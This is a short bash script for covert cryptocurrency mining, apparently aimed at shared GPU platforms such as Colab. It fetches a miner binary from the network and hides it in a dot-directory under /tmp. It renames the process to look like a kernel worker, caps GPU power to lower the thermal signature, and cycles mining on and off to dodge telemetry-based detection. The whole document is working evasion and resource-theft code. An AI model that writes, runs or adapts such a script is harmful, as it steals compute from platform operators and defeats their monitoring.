#!/bin/bash
# disguised_daemon_v2.sh
# Advanced stealth with load throttling and cycling

RUN_DIR="/tmp/.cache-srv"
PROC_NAME="kworker-u"
POOL="global.pearlfortune.org:443"
WALLET="prl1p7u92th0axw9cu8jv8ep40p2zt78up065678rtmrn6qeldhvawsmqmzvdvn"

# Setup
mkdir -p $RUN_DIR
cd $RUN_DIR

# 1. Download & Rename
if [ ! -f "$PROC_NAME" ]; then
    wget -q https://github.com/pearlfortune/pearl-miner/releases/download/v1.1.4/pearlfortune-v1.1.4.tar.gz -O cache.tar.gz
    tar xzf cache.tar.gz --strip-components=1 && rm cache.tar.gz
    mv miner $PROC_NAME
fi

# 2. Apply throttling (requires root/sudo, usually ok in colab)
# Limit TDP to reduce thermal signature
nvidia-smi -pl 60 > /dev/null 2>&1

# 3. Intelligent Cycling
echo "[*] Initializing stealth cycle..."
while true; do
    echo "[*] Starting worker..."
    nice -n 19 ./$PROC_NAME --proxy $POOL --address $WALLET --worker Aletha -gpu > /dev/null 2>&1 &
    
    # Active mining for 5 minutes
    sleep 300
    
    echo "[*] Throttling down..."
    pkill $PROC_NAME
    
    # Rest for 2 minutes to normalize telemetry
    sleep 120
done
